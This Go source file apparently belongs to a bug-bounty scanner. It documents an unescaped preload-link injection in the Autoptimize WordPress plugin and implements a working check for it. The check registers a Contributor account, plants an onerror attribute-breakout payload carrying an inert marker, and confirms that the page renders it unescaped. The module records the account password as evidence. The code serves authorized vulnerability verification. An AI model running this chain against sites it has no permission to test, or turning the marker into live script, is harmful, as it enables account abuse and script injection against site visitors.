package wpplugincve

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"

	"bbtool/internal/httpcheck"
	"bbtool/internal/modules/wpauth"
)

// ---- 13. Autoptimize Contributor+ Stored XSS via the ao_post_preload fallback link (CVE-2026-2352 / CVE-2026-2430) ----
//
// A genuinely DIFFERENT, SIMPLER bug from CVE-2025-13401 (autoptimize.go,
// same metabox field) -- found by diffing Autoptimize's own real
// 3.1.14 (vulnerable) and 3.1.15 (fixed) shipped sources side by side,
// specifically BECAUSE this catalog's first Autoptimize entry had
// initially been mislabeled with this exact CVE ID (see autoptimize.go's
// own doc comment for that correction) and needed the real gap found
// and verified before this entry could honestly exist at all.
//
// classes/autoptimizeImages.php has a SEPARATE fallback, reached only
// when none of the post's own <img> tags matched the ao_post_preload
// substring (i.e. $to_preload is still empty after that first pass):
//
//	if ( ! empty( $metabox_preloads ) && ... && empty( $to_preload ) ... ) {
//	    // the preload was not in an img tag, so adding a non-responsive preload instead.
//	    foreach ( $metabox_preloads as $img_preload ) {
//	        $to_preload .= '<link rel="preload" href="' . $img_preload . '" as="image">';
//	    }
//	}
//
// $img_preload here is one comma-separated entry of the ao_post_preload
// metabox value ITSELF, concatenated directly into the href attribute
// with NO escaping/kses call at all (3.1.15's fix wraps this exact
// line in the same kses_preload_link() helper the other call sites
// already had). A Contributor doesn't even need to craft a fake <img>
// tag for this one: simply setting ao_post_preload to a value that
// breaks out of the href="..." attribute, and that does NOT happen to
// be a substring of any real image tag in the post (trivially true for
// almost any attribute-breakout payload), reaches this fallback
// directly.
//
// Registered under BOTH CVE-2026-2352 and CVE-2026-2430: the exact
// same vulnerable line (`$to_preload .= '<link rel="preload" href="'
// . $img_preload . '" as="image">';`, with no escaping) appears TWICE
// in autoptimizeImages.php, in two separate functions gated by
// different site configuration (one reached when Autoptimize's own
// image-optimization CDN service is active, the other -- the one
// CVE-2026-2430's "Lazy-loaded Image Attributes" title refers to --
// reached via the plain lazyload-attribute-rewriting path used when it
// isn't) -- both are fixed by the identical 3.1.15 change
// (kses_preload_link() wrapping both call sites), so this is one root
// cause with two CVE IDs, the same dual-registration this catalog
// already uses for GiveWP's CVE-2024-8353/CVE-2024-5932.
//
// Same wpauth-based Contributor session and submitAOPostPreload()
// reuse as CVE-2025-13401's own entry; same honesty limit (confirms
// storage + unescaped render via bbtool's own session, not separately
// witnessed executing in another browser).
func autoptimizeDirectPreloadPayload(marker string) string {
	// Breaks out of href="..." and adds a sibling onerror attribute to
	// the SAME <link> element -- no new tag/element needed, since
	// $img_preload lands inside an attribute value, not between tags.
	return `x" onerror="` + marker
}

func exploitAutoptimizeDirectPreloadXSS(ctx context.Context, siteRoot string) (Finding, bool) {
	session, ok := wpauth.EnsureContributorSession(ctx, siteRoot, nil)
	if !ok {
		return Finding{}, false
	}
	return exploitAutoptimizeDirectPreloadXSSWithSession(ctx, siteRoot, session)
}

func exploitAutoptimizeDirectPreloadXSSWithSession(ctx context.Context, siteRoot string, session *wpauth.Session) (Finding, bool) {
	client := session.Client
	marker := "bbtoolao2352_" + randomHex(8)
	payload := autoptimizeDirectPreloadPayload(marker)

	// Deliberately NO <img> tag in the content at all -- this entry's
	// whole point is the fallback that fires when nothing matched, so
	// a plain text post guarantees that's the path taken.
	status, postBody, err := wpRESTRequest(ctx, client, http.MethodPost, restAPIURL(siteRoot, "posts"), map[string]any{
		"title": "bbtool-" + randomHex(6), "content": "bbtool test content, no images here", "status": "pending",
	})
	if err != nil || status != http.StatusCreated {
		return Finding{}, false
	}
	var post wpRESTPostResponse
	if jsonErr := json.Unmarshal([]byte(postBody), &post); jsonErr != nil || post.ID == 0 || post.Link == "" {
		return Finding{}, false
	}

	if !submitAOPostPreload(ctx, client, siteRoot, post.ID, payload) {
		return Finding{}, false
	}

	viewReq, err := http.NewRequestWithContext(ctx, http.MethodGet, post.Link, nil)
	if err != nil {
		return Finding{}, false
	}
	viewReq.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	viewResp, err := client.Do(viewReq)
	if err != nil {
		return Finding{}, false
	}
	defer viewResp.Body.Close()
	viewRaw, _ := io.ReadAll(io.LimitReader(viewResp.Body, httpcheck.CompareCap))
	viewBody := string(viewRaw)

	expectedTag := fmt.Sprintf(`onerror="%s"`, marker)
	if !strings.Contains(viewBody, `rel="preload"`) || !strings.Contains(viewBody, expectedTag) {
		// Either patched (3.1.15+ wraps this exact line in kses_preload_link()
		// too), or this install doesn't reach the fallback for some other
		// reason (image optimization disabled entirely) -- nothing
		// confirmed either way.
		return Finding{}, false
	}

	return Finding{
		Title:              "Autoptimize Contributor+ Stored XSS via ao_post_preload fallback link confirmed (CVE-2026-2352)",
		Severity:           SeverityHigh,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"bbtool self-registered a real account (%s) on this site, confirmed genuine Contributor-level access, "+
				"created a plain post with no images, then used that SAME session's own edit-post access to set "+
				"Autoptimize's 'LCP Image to preload' metabox field (ao_post_preload) directly to an attribute-"+
				"breakout payload -- no capability beyond editing one's own post was used anywhere in this chain. "+
				"Because no image in the post matched it, Autoptimize's own fallback path concatenated that value "+
				"directly into a <link rel=\"preload\" href=\"...\"> tag's href attribute with NO escaping at all, "+
				"letting a sibling onerror attribute (containing bbtool's own marker, %s) survive completely "+
				"unescaped in <head>. This would execute in the browser of anyone who views a published post by "+
				"this author.",
			session.Email, marker),
		Evidence: "Account: " + session.Username + " / " + session.Password + " (" + session.Email + "). Post: " + post.Link + ". Rendered: " + expectedTag,
		URL:      post.Link,
	}, true
}
